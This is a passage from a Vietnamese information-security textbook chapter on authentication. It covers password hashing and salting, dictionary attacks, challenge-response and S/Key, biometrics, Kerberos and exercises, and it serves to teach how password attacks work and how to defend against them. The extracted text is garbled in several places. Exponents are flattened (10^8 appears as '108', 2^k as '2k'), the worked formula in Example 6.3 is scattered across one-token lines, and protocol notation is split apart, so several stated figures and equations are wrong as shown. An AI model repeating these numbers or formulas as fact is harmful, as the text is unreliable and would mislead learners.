8. Hãy phân tích sơ đồ tấn công sau đây và cho biết Eve sẽ thu được gì?
9. Giả sử sự tồn tại của một hệ thống cơ quan CA (phát hành chứng chỉ khóa công khai) ở Việt nam như sau: tại hai thành phố lớn Hà nội và Hồ chí minh
mỗi quận có một CA độc lập nằm dưới một CA chung cho cả thành phố;


![is-textbook trang 123](../assets/is-textbook/p0123.webp)


## Trang 124
<a id="p124"></a>

Cơ sở An toàn Thông tin – 2014
123 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội mỗi tỉnh thành khác đều chỉ có đúng một CA đại diện; cả nước có chung một CA cấp cao nhất quản lý các tỉnh thành. Mô tả các bước để một người ở quận Ba đình, Hà nội có thể chứng thực khóa công khai của một người sống tại Đà nẵng.
10. Hãy phân tích thử xem sơ đồ sau có thể là giải pháp để khắc phục điểm yếu của giao thức Diffie-Hellman (phần đọc thêm)?
A→ B: αa
B chọn một số ngẫu nhiên b và tính k=αab
B→ A: αb, Ek
(SB
(αa, αb))
A tính k=αab và giải mã Ek
(SB
(αa, αb)) và kiểm định αa
A → B: Ek
(SA
(αa, αb))
Ở đây SA
và SB
là các hàm sinh chữ ký của A và B


## Trang 125
<a id="p125"></a>

Cơ sở An toàn Thông tin – 2014
124 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Phần II. Kiểm Soát Hệ Thống
Chương VI
XÁC THỰC
Chương này sẽ trình bày một cách hệ thống các khái niệm và vấn đề cơ bản liên quan đến chủ đề Xác thực (authentication). Khung trình bày của chương này có tham khảo từ chương 11 (Authentication) của [S1]. Tuy nhiên chúng tôi mở rộng thêm các vấn đề liên quan đến các giao thức xác thực dựa mật khẩu và cung cấp thêm phương án thực tế đã được sử dụng trong hệ thống giao thức xác thực và bảo mật Kerberos nổi tiếng. Nội dung trình bày cụ thể của chương này
- Các khái niệm cơ bản
- Phương pháp xác thực bằng mật khẩu
- Kỹ thuật thách thức – đáp ứng
- Kỹ thuật sinh trắc học
- Kỹ thuật dựa địa điểm
- Phối hợp các phương pháp
- Đọc thêm: tấn công mật khẩu trên đường truyền và hướng giải quyết dựa
Kerberos
6.1 KHÁI NIỆM CƠ BẢN
Trong thế giới thực (giữa các thực thể xã hội), khái niệm xác thực
(authentication) thường gắn liền với các ngữ cảnh giao tiếp giữa 2 bên (hoặc nhiều hơn) và một bên nào đó tiến hành thủ tục xác minh xem phía bên kia có là đối tượng thực sự có danh tính đúng như đối tượng đó cung cấp hay là kẻ giả mạo danh tính.
Trong thế giới máy tính (xử lý thông tin số và kết nối mạng), chúng ta cũng có những thủ tục tương tự, tuy nhiên khái niệm các bên tham gia có khác. Những chủ thể trực tiếp (subject) tham gia vào môi trường là các chương trình phần mềm, chính xác là các tiến trình, nhưng chúng hoạt động thay mặt cho (dưới sự điều khiển) của các thực thể bên ngoài (external entity), thông thường là những người sử dụng (user). Vì vậy về mặt kỹ thuật, cơ chế xác thực chính là cơ chế gắn kết (binding) của một danh tính (của thực thể bên ngoài) với một chủ thể bên trong hoạt động thay mặt (subject).


## Trang 126
<a id="p126"></a>

Cơ sở An toàn Thông tin – 2014
125 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
- Những thực thể bên ngoài phải cung cấp những thông tin để hệ thống có thể xác minh đúng danh tính. Những thông tin này có thể một hoặc một số trong các thể loại sau:
- Những gì mà thực thể biết (một thông tin bí mật nào đó, ví dụ như mật khẩu)
- Một cái gì mà thực thể sở hữu (ví dụ như một loại thẻ)
- Một yếu tố nằm ngay tại bản thể của thực thể (ví dụ như dấu vân tây hay đặc trưng võng mạng mắt)
- Vị trí hiện thời của thực thể (ví dụ như đang đứng trước mặt của một máy khách hàng đầu cuối nào đó)
Sau đây chúng ta sẽ đưa ra một cách định nghĩa chặt chẽ, tương đối hình thức
(formal) về hệ thống xác thực.
6.1.1 Định nghĩa hệ xác thực
Quá trình xác thực bao gồm việc tiếp nhận thông tin xác thực từ phía thực thể rồi phân tích thông tin và dữ liệu lưu trữ để xác minh xem thực sự thông tin đó có liên kết với thực thể. Đó chính là một phát biểu tóm tắt về quá trình xác thực; nó cũng tiết lộ điểm chính của cơ chế thực hiện: rõ ràng là phía hệ thống cũng cần lưu trữ một số thông tin cần thiết để phân tích và đối sánh. Một cách hình thức, ta thấy một hệ thống xác thực ở dạng đầy đủ là một bộ 5 thành phần (A,C,F,L,S) như sau:
A: tập hợp các thông tin xác thực có dạng xác định mà các thực thể sẽ sử dụng để chứng minh danh tính
C: tập hợp các thông tin đối chứng mà hệ thống lưu trữ sử dụng trong việc xác minh thông tin danh tính mà thực thể cung cấp.
F: tập hợp các hàm xác minh được sử dụng để biến đổi thông tin xác thực (thuộc tập A) mà thực thể cung cấp về cùng dạng với thông tin đối chứng (thuộc tập C), tức là các hàm f∈F mà f: A→ C.
L: tập hợp các hàm logic thực hiện xác thực danh tính, tức là các hàm l∈L, l:∈A×C→{ true, false}.
S: tập hợp một số thủ tục cho phép các thực thể tạo ra hoặc thay đổi các thông tin xác thực (thuộc tập A) hay thông tin đối chứng (thuộc tập C).
Ví dụ 6.1: với một hệ thống mật khẩu thô sơ lưu trữ mật khẩu dạng bản rõ thì A là tập các mật khẩu người dùng sẽ chọn, C chính bằng A, F có một thành phần là hàm đồng nhất, tức F={I}, còn L chỉ có một hàm duy nhất là so sánh, L={eq}, và S là tập các thủ thực thiết lập/thay đổi mật khẩu.
6.2 SỬ DỤNG MẬT KHẨU
Phương pháp sử dụng mật khẩu chính là một ví dụ điển hình của cơ chế xác thực dựa trên điều mà thực thể biết: NSD (người sử dụng) đưa ra một mật khẩu và hệ thống


## Trang 127
<a id="p127"></a>

Cơ sở An toàn Thông tin – 2014
126 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội sẽ xác minh nó. Nếu mật khẩu quả thật là cái được đăng ký trước với NSD, danh tính của NSD sẽ được xác thực. Ngược lại, mật khẩu sẽ bị từ chối và thủ tục xác thực thất bại. Thông thường mật khẩu là một chuỗi ký tự có độ dài xác định; ký tự mật khẩu phải được chọn từ một bộ (bảng) ký tự qui định trước. Không gian mật khẩu là tập tất cả các mật khẩu có thể xây dựng được từ qui ước mật khẩu. Ví dụ, có một hệ thống yêu cầu mật khẩu phải là một chuỗi 8 chữ số (tứ là ký tự „0‟-„9‟); như vậy không gian mật khẩu là tập tất cả các chuỗi 8 chữ số (“00000000” đến “99999999”), và như vậy không gian này có 108 mật khẩu.
Để đảm bảo an toàn, người ta không lưu trữ mật khẩu ở dạng bản rõ tại máy chủ.
Tại sao vậy? Vì sự có mặt một tệp mật khẩu lưu tại máy chủ sẽ rất nguy hiểm: chỉ cần một sơ suất nhỏ là tệp này có thể bị truy nhập bởi những người không được phép (hoàn cảnh ví dụ: admin/superuser quên logout khi đi ra ngoài chốc lát để cho có kẻ lẻn vào thao tác nhanh ăn cắp thông tin quan trọng), và toàn bộ mật khẩu của mọi NSD sẽ bị lộ.
Thậm chí nếu như tệp mật khẩu này được bảo vệ (tức là mật mã bằng khóa mật) thì cũng không đảm bảo an toàn cao vì khóa mật mã vẫn phải lưu ở đâu đó thuật tiện sử dụng liên tục, tức là cũng có thể bị lộ với kẻ tấn công cao tay (vẫn trong hoàn cảnh ví dụ khi kẻ địch lẻn vào nói trên).
Vì vậy, các hệ điều hành luôn xây dựng A (tập mật khẩu) và C (tập thông tin đối chiếu lưu trữ phía hệ thống) là khác nhau. Đương nhiên, các hàm f∈F được sử dụng để biến đối một giá trị a∈A về c=f(a) ∈C để đối chiếu. Giải pháp thường dùng là sử dụng các hàm băm vì ngay cả khi giá trị c=f(a) ∈C có bị lộ vì lý do nào đó, thì kẻ tấn công cũng không lấy được mật khẩu a. Hơn nữa kích thước các tập A và C cũng có thể khác nhau. Một phần thông tin của một giá trị c∈C có thể được dùng để xác định hàm băm f∈F được dùng cho cặp (a,c) này. Chẳng hạn như trong một phiên bản truyền thống
của cơ chế mật khẩu trong hệ điều hành Unix, có một tập 4096 hàm băm được sử dụng;
mỗi giá trị c∈C là một chuỗi 13 ký tự, trong đó 11 ký tự là chuỗi băm từ a∈A, còn 2 ký tự được dùng để xác định 1 trong số 4096 hàm băm được dùng.
Ví dụ 6.2: Mô tả chi tiết hơn hệ thống mật khẩu Unix. Mỗi mật khẩu của Unix có thể có tối đa 8 ký tự ASCII, loại trừ mã 0, tức là còn 127 giá trị tất cả. Như vậy A có xấp xỉ 6.9 ×1016 mật khẩu. Tuy nhiên, tập C bao gồm các chuỗi có đúng 13 ký tự, nhưng lấy từ bảng chữ có kích thước 64. Như vậy C có khoảng 3.0×1023 thành viên.
Nhiều hệ thống phiên bản UNIX lưu trữ tập C này trong tệp /ect/passwd mà tất cả các user đều đọc được. Tuy nhiên, một số phiên bản khác lại lưu trong các file dấu mà chỉ truy nhập được bởi superuser. Các hàm băm f∈F được xây dựng như là các phiên bản của thuật toán mã hóa DES với sự thay đổi tùy chọn của một biến đổi hoán vị. Các thủ tục xác thực của UNIX bao gồm login, su và một số chương trình khác cho phép xác thực mật khẩu NSD trong quá trình thực hiện. Hệ thống sử dụng một số thành phần cầu tạo trong C mà NSD có thể không biết tới. Các thủ tục chọn mật khẩu là passwd hay nispassw cho phép thay đổi các thông tin mật khẩu gắn với NSD


## Trang 128
<a id="p128"></a>

Cơ sở An toàn Thông tin – 2014
127 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
6.2.1 Tấn công Mật Khẩu
Mục đích của một hệ xác thực là đảm bảo sao cho các thực thể truy nhập (NSD) phải được định danh chính xác.Nếu một NSD có thể đoán được mật khẩu của người khác thì kẻ đó có thể mạo dạnh người này. Mô hình xác thực đã đề cập cho chúng ta cách nhìn hệ thống về vấn đề này. Mục đích của kẻ tấn công chính là đề tìm một giá trị a∈A sao cho với một f∈F nào đó, sẽ có f(a) =c∈C; c chính là thành phần đối chiếu ứng với thực thể bị tấn công. Việc đoán mật khẩu của một NSD nào đó thành công cần thông qua việc xác định xem một mật khẩu a (đoán) có gắn liền với một NSD đó hay không, tức là thông qua việc thực hiện f(a) hay xác thực bằng thủ tục l(a). Vì vậy chúng ta có 2 tiếp cận để bảo vệ mật khẩu, được sử dụng đồng thời.
1. Che dấu đủ thông tin để một trong các thành phần a, c hay f là không thể tìm thấy.
2. Chống truy nhập đến các hàm xác thực trong L.
Từ đó chúng ta thấy sẽ có nhiều kiểu tấn công cũng như cơ chế bảo vệ khác nhau.
Tấn công từ điển
Một hình thái tấn công mật khẩu phổ biến nhất là thông qua cơ chế thử vét cạn một tập mật khẩu khả nghi thiết lập sẵn (từ điển). Thiết lập tập mật khẩu đơn giản là thông qua việc đoán mật khẩu dựa vào một số thôn tin như các dạng/kết cấu mật khẩu hay được sử dụng và các thông tin cá nhân liên quan có thể có được như tên, tuổi, ngày sinh, số điện thoại, tên người thân cận … của đối tượng mà kẻ tấn công nhằm tới. Việc thử vét cạn từ điển có thể tiến hành theo 2 cung cách:
- Tấn công ngoại tuyến (off-line attack): Đòi hỏi kẻ tấn công phải truy cập được tới tập thông tin đối chứng (tập C) và biết các hàm xác minh. Từ đó kẻ địch chỉ việc tiến hành thử lần lượt mỗi mật khẩu trong từ điển, xem giá trị thu được khi tác động bằng một hàm xác minh có rơi vào tập C hay không.
- Tấn công trực tuyến (on-line attack): Đỏi hỏi kẻ tấn công phải truy nhập (gọi tới) được các hàm logic L, để lần lượt gọi kiểm tra xem l(g) có trả lại thành công, với mỗi mật khẩu g trong từ điện, và hàm l từ L. Ví dụ: đoán-thử bằng cách gọi chức năng login vào hệ thống
Để đề phòng cả hai tiếp cận này, các cơ chế phòng vệ phải đặt mục đích kéo dài tối đa thời gian kẻ địch có thể tiến hành thử một mật khẩu đoán. Ta có công thức
Anderson sau đây, có thể sử dụng để đánh giá cơ hội có thể thực hiện được một tấn công từ điển. Hãy gọi P là xác suất mà một kẻ tấn công có thể đoán thành công 1 mật khẩu trong khoảng thời gian cho trước. Gọi G là số lượng mật khẩu đoán có thể kiểm tra đúng/sai trong một đơn vị thời gian nào đó. Gọi T là khoảng thời gian kẻ địch đầu tư cho việc thử đoán, tính theo một đơn vị thời gian. Gọi N là số mật khẩu cần thử
(kích thước từ điển). Ta có:


## Trang 129
<a id="p129"></a>

Cơ sở An toàn Thông tin – 2014
128 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
N
TG
P ≥
Ví dụ 6.3: Trong một hệ thống, mật khẩu được tạo bởi các ký tự từ một bảng chữ cái có kích thước 96. Giả thiết một kẻ tấn công có công cụ cho phép có thể thử 104 mật khẩu trong một giây. Người thiết kế hệ thống này muốn đảm bảo kẻ địch không thể có cơ hội trên 50% trong tấn công vét cạn không gian mật khẩu trong vòng một năm. Vậy độ dài mật khẩu cần qui định tối thiểu là bao nhiêu?
11
4
10
31
.
6
5
.
0
10
)
60
60
24
365
(
×
=
×
×
×
×
=
≥
N
TG
P
Do đó chúng ta cần tìm s thỏa mãn 11
0
10
31
.
6
96 ×
≥
∑
=
s
i
i . Do đó s ≥ 6.
6.2.2 Các cơ chế phòng vệ
Phòng vệ qua cơ chế mật khẩu
Mật khẩu cần được tạo ra sao cho khó đoán. Lý tưởng là sinh mật khẩu ngẫu nhiên, tức là đảm bảo xác suất chọn mỗi mật khẩu trong không gian cho phép là như nhau. Tuy nhiên mật khẩu ngẫu nhiên là quá khó nhớ nên thường không được dùng. Vì vậy việc chọn đặt mật khẩu của người dùng thông thường có các xu hướng như sau:
- Chọn mật khẩu dựa vào các thông tin cá nhân, ví dụ như tên tài khoản, tên người dùng, tên máy tính hoặc địa điểm, mã số thẻ các loại, số điện thoại, ngày sinh …
- Một số người dùng cũng chọn và ghép các từ trong từ điển (các loại, các ngôn ngữ khác nhau)
- Nhiều người dùng có xu hướng đặt mật khẩu sao cho phát âm được, đọc được
(pronounceable).
Tuy nhiên tất cả các xu hướng trên sẽ tạo khả năng cho kẻ tấn công từ điển thành công tăng lên nhiều vì từ điển các mật khẩu có thể chọn theo các xu hướng trên là thu hẹp hơn không gian đầy đủ rất nhiều. Vì vậy các quản trị hệ thống có tính bảo mật cao cần phổ biến kỹ cho người dùng tầm quan trọng của việc biết chọn mật khẩu tốt, khó đoán. Vấn đề để người dùng hoàn toàn tự quyết chọn mật khẩu cũng dễ đưa đến mật khẩu tồi. Vì vậy trong một số hệ thống người ta đề xuất sử dụng cơ chế
“proactive password checking”, tức là mật khẩu đã chọn của người sử dụng sẽ được hệ thống kiểm tra đánh giá trước, nếu thấy chưa đủ tốt (theo các thuật toán đánh giá dựa vào một số tiêu chí đã được khảo sát nghiên cứu kỹ), sẽ yêu cầu người sử dụng phải đặt lại mật khẩu khác. Quá trình đó có thể lặp đi lặp lại cho đến bao giờ chương trình đánh giá mật khẩu này chấp nhận mật khẩu mới của người dùng.


![is-textbook trang 129](../assets/is-textbook/p0129.webp)


## Trang 130
<a id="p130"></a>

Cơ sở An toàn Thông tin – 2014
129 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Cơ chế làm chậm tấn công từ điển
Cơ chế này thường gọi là thêm muối (salting), tức là hệ thống “trộn thêm” một chuỗi bit ngẫu nhiên vào chuỗi mật khẩu cung cấp của người dùng khi đăng nhập, trước khi tiến hành thủ tục băm và chuyển cho các thao tác kiểm tra tiếp theo. Không gian mật khẩu coi như được nở ra theo hàm mũ nhờ vào việc trộn chuỗi bit ngẫu nhiên
(hay gọi là các bit muối – salt bit). Trong thực tế chuỗi bit này có thể coi là một tham số khóa của hệ thống và được hệ thống lưu trữ theo tên người dùng. Vì kẻ tấn công hoàn toàn không thể đoán được chuỗi bit này (ngẫu nhiên), nên bắt buộc phải thử tấn cả các khả năng của nó, dù chỉ là thử một mật khẩu đoán thử nào đó. Vì vậy quá trình tấn công sẽ bị làm chậm 2k lần, với k là độ dài chuỗi bit muối.
Ví dụ 6.4: Hệ mật khẩu Vanilla Unix sư dụng cơ chế salt. Hàm băm của nó chính là một biến thể của thuật toán sinh mã DES với 25 vòng lặp, tác động lên thông điệp 0; Tức là giá trị băm của giá trị X sẽ là DESX
(0). Bảng biến đổi E trong thuật toán
DES cải biến này sẽ có 12 bit tùy chọn, tức là có thể có 4096 version khác nhau. Với việc sử dụng 12 salt bit, rõ ràng kẻ tấn công sẽ phải tốn thời gian thử 1 mật khẩu lâu hơn đến 4096 lần.
Ở trên chủ yếu ta đã phân tích các cơ chế làm chậm tấn công dạng ngoại tuyến
(off-line), khi kẻ thù bằng cách nào đó có được truy nhập vào tập C. Trong tấn công trực tuyến (on-line), kẻ địch sẽ sử dụng các lời gọi hệ thống trong tập L, điều không thể tránh khỏi vì đó là cơ chế mọi người dùng hợp pháp đều thông qua để đăng nhập. Để làm chậm, giảm thiểu khả năng của kẻ địch, người ta có thể tìm cách thu ngắn số lần thử mật khẩu:
- Có thể tăng thời gian trễ giữa 2 lần thử không thành công theo một hàm tăng nhanh, ví dụ hàm mũ (Exponential Backoff )
- Có thể đặt ngưỡng cho phép gõ sai mật khẩu và bắt dừng khá lâu khi bị vượt ngưỡng, thậm chí tháo bỏ quyển đăng nhập .
- Có thể giảm lỏng (Jailing), tức là đưa vào một môi trường mô phỏng thử nghiệm để nghiên cứu hành vi của kẻ tấn công.
Ngoài các biện pháp đã nêu lên (trong toàn bộ phần 2), ta cũng cần qui định chu kỳ người sử dụng phải thay đổi mật khẩu. Một mật khẩu cũ đến hạn (quá tuổi sử dụng) sẽ phải bị thay thế. Người sử dụng sẽ có thời gian để lựa chọn mật khẩu mới (thông qua việc nhắc, đếm dần từng ngày, trước khi tiến hành bắt đổi mật khẩu). Ngược lại, khi đã thay đổi mật khẩu mới, người dùng sẽ bị cấm thay đổi mật khẩu trong một thời gian đủ lâu để có thể đảm bảo sử dụng mật khẩu mới thực sự (và ghi nhớ được nó). Điều này cần có để bắt buộc người dùng phải thực sự tôn trọng luật thay đổi mật khẩu đã quá hạn, không thể cố tình đối phó với qui định để quay về dùng lại mật khẩu cũ một cách dễ dàng.


## Trang 131
<a id="p131"></a>

Cơ sở An toàn Thông tin – 2014
130 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
6.3 THÁCH THỨC – ĐÁP ỨNG
Phương pháp xác thực bằng mật khẩu truyền thống có một vấn đề cơ bản là tính sử dụng lại của mật khẩu. Mật khẩu phải dùng đi dùng lại nhiều lần, một khi có kẻ quan sát tóm bắt được mật khẩu, hắn hoàn toàn có thể đóng giả thay thế người chủ mật khẩu để đăng nhập hệ thống thành công. Như ta đã nêu trước đây, nếu kẻ địch nghe trộm ở đường truyền kết nối terminal và hệ thống thì sau đó có thể dùng cơ chế phát lại
(replay) để đăng nhập giả mạo thành công.
Vì vậy cơ chế thách thức – đáp ứng (challenge- response) có thể được sử dụng để khắc phục vấn đề này. Hai bên, User (U) và hệ thống (S) có thể thống nhất với nhau trước để thiết lập một hàm f bí mật; sau đó cơ chế đăng nhập sẽ gồm các bước cơ bản như sau:
U→S: yêu cầu đăng nhập
S→U: r, một giá trị sinh ngẫu nhiên
U→S: f(r)
Hệ thống có thể kiểm tra vì cũng tự sinh được f(r). Rõ ràng các thông tin gửi qua lại trên đường truyền là liên tục thay đổi (vì r ngẫu nhiên) và do đó kẻ địch không thể sử dụng tấn công phát lại. Tất nhiên việc thống nhất trước một hàm bí mật f có vẻ là một yêu cầu lạ và không đơn giản. Thực ra thực hiện điều này không khó vì nó cũng tương đướng với việc xác lập một mật khẩu người dùng (bí mật chung giữa user và hệ thống).
Ví dụ 6.5: Hàm f có thể là một hàm mật mã đối xứng phổ biến. Ví dụ như ta có thể sử dụng f(X) = DESK
(X) trong đó K là giá trị băm của mật khẩu, chính là giá trị bí mật chia sẻ giữa người dùng và hệ thống.
Một ví dụ nổi tiếng khác về xác thực bằng thách thức – đáp ứng là cơ chế mật khẩu dùng chỉ một lần (one-time password), được gọi là S/Key đề xuất bởi L. Lamport.
Ý tưởng của Lamport là sử dụng chuỗi giá trị băm liên tiếp, mỗi giá trị trong chuỗi này sẽ được dùng như một mật khẩu, bắt đầu kể từ phần tử cuối cùng (sinh ra cuối cùng trong chuỗi băm). Như vậy sự thách thức và đáp ứng nằm ở chỗ khi băm mật khẩu cung cấp bởi người dùng ở lần đăng nhập thứ i+1 hệ thống phải nhận được mật khẩu đã sử dụng ở lần thứ i (ngay kế trước).
6.4 XÁC THỰC QUA SINH TRẮC
Các đặc trưng sinh trắc học trên cơ thể con người có thể được sử dụng để xác định duy nhất từng cá thể. Nhận dạng thông qua đặc điểm sinh trắc đã có từ rất xa xưa, chẳng hạn như việc xác định danh tính người thông qua giọng nói, hay đặc điểm khuôn mặt. Khoa học nghiên cứu về sinh trắc đã cho biết một số yếu tố sinh trắc có thể sử dụng để xác định mang tính duy nhất, như liệt kê sau đây:
- Dấu vân tay: là một trong những đặc điểm nhận dạng sinh trắc phổ biến sử dụng nhất (sử dụng từ rất lâu trong lĩnh vực tìm kiếm tội phạm). Dấu vân tay


## Trang 132
<a id="p132"></a>

Cơ sở An toàn Thông tin – 2014
131 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội có thể được số hóa và đưa vào máy tính thông qua thiết bị quét. Tuy nhiên nhận dạng dấu vân tay không đơn giản là so sánh ảnh bitmap (điều hầu như là bất khả thi vì chúng thường khá lớn và rất dễ khác biệt do xô lệch khi chụp quét). Cơ chế xử lý ở đây là xây dựng một biểu diễn đồ thị từ một ảnh vân tay, trong đó mỗi đỉnh là một dạng đặc trưng xác định trước (ví dụ như chóp uốn).
Vì vậy bài toán nhận dạng dấu vân tay có thể chuyển về thành một vấn đề thuật toán kinh điển là so khớp đồ thị (graph matching).
- Giọng nói: Có thể sử dụng theo hai cách – so khớp về giọng và so khớp về nội dung. So khớp giọng nói là so khớp với các mẫu đã được ghi nhận trong cơ sở dữ liệu hệ thống. Kỹ thuật này được thực hiện thông qua việc phân tích chiết suất các đặc tính tín hiệu và từ đó thực hiện các phép kiểm tra giả thiết thống kê (statistical hypothesis). Ngược lại so khớp nội dung không quan tâm đến người nói mà chỉ cần kiểm tra nội dung của cầu trả lời có phù hợp câu hỏi hay không
- Mắt: Ảnh võng mạc mắt cũng được xem là dấu hiệu xác định duy nhất cho từng người. Ảnh có thể thu được thông qua máy chụp (khi nhìn vào khe chỉ định của máy đo), sau đó được phân tích để xác định các yếu tố đặc trưng. Các phép kiểm tra giả thiết thống kê cũng được sử dụng để loại bỏ sự trùng khớp ngẫu nhiên.
- Mặt: Tương tự các phương pháp trên, khi mặt được giữ cố định, người ta có các thiết bị để chụp và chiết xuất các yếu tố đặc trưng cần thiết mà tổ hợp của chúng được cho là có thể xác định duy nhất đối tượng.
- Mẫu gõ phím (keystroke pattern): Mặc dù đây là một quá trình động, việc theo dõi ghi nhận tốc độ, các khoảng trễ trong khi gõ phím có thể đưa lại những mẫu gõ phím mang tính đặc trưng của mỗi người. Các đặc trưng chiết xuất
(mẫu gõ) cũng có thể được sử dụng để so khớp với mẫu có sẵn để sử dụng vào xác thực.
6.5 XÁC THỰC QUA ĐỊA ĐIỂM
Xác minh thông qua việc nhận biết địa điểm của đối tượng có thể được sử dụng như một yếu tố hỗ trợ quan trọng trong xác thực, chính xác hơn là dùng vào lọc bỏ đối tượng mạo danh. Chẳng hạn như nếu một người là một nhân viên quan trọng của một ngân hàng trung ương tại một nước nào đó đăng nhập vào hệ thống máy tính của ngân hàng từ một địa chỉ IP rất xa xôi, có thể là ở một nước ngoài xa lạ hoặc thù địch, thì hệ thống có thể nghi ngờ khả năng đang bị tấn công mạo danh bởi thế lực nào đó bên ngoài. Cơ chế này thường dùng kết hợp với các cơ chế xác thực khác để tạo nên tính an toàn cao.


## Trang 133
<a id="p133"></a>

Cơ sở An toàn Thông tin – 2014
132 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
6.6 PHỐI HỢP NHIỀU PHƯƠNG PHÁP
Khi cần đảm bảo tính an toàn cao nhất cho việc đăng nhập hệ thống, người ta thường phối hợp các phương pháp nói trên, chẳng hạn như phối hợp xác thực bằng mật khẩu với xác thực dấu vân tay, phối hợp xác thực dấu vân tay và vị trí địa điểm …
Ngoài ra để tạo ra một thách thức cao nhất đối với những kẻ tấn công hệ thống có thể được cài đặt để thường xuyên thay đổi cách thức phối hợp các loại hình xác thực, tức là thay đổi cấu hình của chế độ xác thực. Một số hệ điều hành dựa trên Unix cho phép sử dụng một cơ chế đặt cấu hình được gọi là pluggable authentication modules (PAM).
★
6.7 TẤN CÔNG MẬT KHẨU TRÊN ĐƯỜNG TRUYỀN
Là một trong những hình thức tấn công nguy hiểm ít được đề cập đến gần đây.
Kẻ tấn công có thể nghe trộm trên đường truyền từ thiết bị đầu cuối (có thể chỉ gồm màn hình và bàn phím, chuột) và CPU trung tâm. Vì vậy nó cũng được gọi là tấn công máy trạm cuối (terminal attack) Với khả năng nghe trộm này, bất cứ thông tin trao đổi qua lại nào giữa thiết bị terminal và CPU đều có thể bị kẻ tấn công ghi lại và sau đó dùng vào thực hiện kiểu tấn công phát lại (replay attack). Vì vậy dù mật khẩu đã bị mã hóa hay băm trước khi gửi đi cũng không ngăn cản được kẻ địch giả mạo đáp ứng thành công bằng việc đơn giản là phát lại các thông tin dữ liệu đã nghe trộm ở phiên trước đây.
Tấn nhiên loại tấn công này có thể chống được bằng một cơ chế thách thức đáp ứng, có thể vẫn là sử dụng một mật khẩu duy nhất nhưng được sử dụng như một tham số khóa bí mật của hàm đáp ứng. Các bước thực hiện cụ thể như sau:
A → System: Alice
S → A: r, được sinh ngẫu nhiên bởi S
A → S: fz
(r)
trong đó, z là một giá trị băm của mật khẩu mà A đã tạo với hệ thống, do đó z có thể coi là một khóa bị mật chung giữa A và S. Kẻ địch dù nghe trộm tất cả các thông điệp trên đường truyền cũng vô tác dụng vì giá trị thách thức r sẽ thay đổi liên tục nên các đáp ứng cũng phải thay đổi theo mới phù hợp.
Trong hệ thống Kerberos, theo một cơ chế thách thức-đáp ứng tương tự, thuật toán Needham-Schroeder đã được cải biến để cho phép hai bên A và B có thể xác thực được nhau khi đã có cùng một “người quen chung”, tức là máy chủ S mà cả A và B đã xác lập bí mật chung (mật khẩu). Chính các mật khẩu này được sử dụng như là khóa đối xứng bí mật để đảm bảo các kênh truyền giữa A hay B với S.


## Trang 134
<a id="p134"></a>

Cơ sở An toàn Thông tin – 2014
133 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
CÂU HỎI VÀ BÀI TẬP
1. Xác thực danh tính khác gì với xác thực thông điệp?
2. Đoạn trích sau đây ([Bishop]) sẽ cung cấp một vài ý tưởng hiện thức hóa một trong hai tiếp cận tấn công mật khẩu. Hãy nêu rõ là tiếp cận nào và phân tích tính đúng đắn.
Many UNIX systems make the files containing complementation information readable only by root. These schemes, which use shadow password files, make the set of complements c in actual use unknown. Hence, there is insufficient information to determine whether or not f(a) is associated with a user. Similarly, other systems make the set of complementation functions F unknown; again, the computation of the value f(a) is not possible
3. Trong định nghĩa chung của một hệ xác thực như là một bộ 5 thành phần (A,C,F,L, S), tại sao thành phần F được nêu như là một tập các hàm xác minh mà không phải đơn giản là chỉ một hàm xác minh chọn trước? Giải thích cụ thể.
4. Một hệ thống điều khiển truy nhập yêu cầu người dùng chọn mật khẩu có 6 ký tự trên bảng chữ kích thước 96 (phải loại trừ các ký tự đặc biệt trong bộ ASCII). Một hãng cạnh tranh thù địch muốn phá hoại hệ thống này quyết định chế tạo một chip thực hiện tấn công từ điển với tốc độ cao; nếu chip thực hiện được 10 nghìn phép thử trong một giây thì giá thành là 1 nghìn đôla, nhưng sau đó cứ tăng được tốc độ gấp hai thì giá thành tăng gấp 3. Vậy muốn thực hiện một kế hoạch tấn công trong vòng 1 tháng với hy vọng thành công ít nhất 50%, kẻ địch sẽ phải đầu tư ít nhất bao nhiều tiền?
5. Một hệ thống điều khiển truy nhập yêu cầu người dùng chọn mật khẩu trên bảng chữ kích thước 96 (phải loại trừ các ký tự đặc biệt trong bộ ASCII). Kỹ thuật muối (Salting) cho phép làm giảm tốc độ thực hiện của tấn công từ điển. Hãy mô tả tóm tắt ý tưởng và cách cài đặt. Nếu ta muốn người dùng chỉ phải nhớ mật khẩu độ dài 4 ký tự, nhưng hệ thống vẫn có tính an toàn tương tự như dùng mật khẩu 7 ký tự thì phải cần dùng bao nhiêu Salt bits?
6. Hãy trình bày cụ thể ý tưởng của Lamport thông qua một số bước tóm tắt bằng tiếng
Anh sau:
h one-way hash function (MD5 or SHA-1, for example)
User chooses initial seed k
System calculates: h(k) = k1
, h(k1
) = k2
, …, h(kn–1
) = kn
Passwords are reverse order: p1
= kn
, p2
= kn–1
, …, pn–1
= k2
, pn
= k1
Cho biết nếu người dùng muốn sử dụng một mật khẩu tối thiểu 3 năm, mỗi ngày đăng nhập hệ thống ít nhất một lần thì người dùng phải chọn trước giá trị tối thiểu của n là bao nhiêu
7. Có thể tiến hành tấn công từ điển đối với hệ thống xác thực loại thách thực-đáp ứng được không? Nêu và phân tích chi tiết ý kiến của mình


## Trang 135
<a id="p135"></a>

Cơ sở An toàn Thông tin – 2014
134 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
8. Captcha (hình vẽ minh họa dưới) có phải là một phương thức xác thực không? Phân tích ý nghĩa của nó.
9. Phân tích mối quan hệ của hệ thống Kerberos (phần đọc thêm dưới đây) và bài toán xác thực.
10. Giao thức sau đây có thể sử dụng để nâng cao sự an toàn của xác thực bằng thách thức- đáp ứng. Hãy phân tích chi tiết
Ta hãy giả thiết là A và B đã chia sẻ một khóa bí mật đối xứng s từ đầu.
A →B: Alice|| Es
(p)
B → A: Es
(Ep
(k))
(Now Alice, Bob share a randomly generated secret session key k)
A →B: Ek
(RA
)
B →A: Ek
(RA
RB
)
A →B: Ek
(RB
)


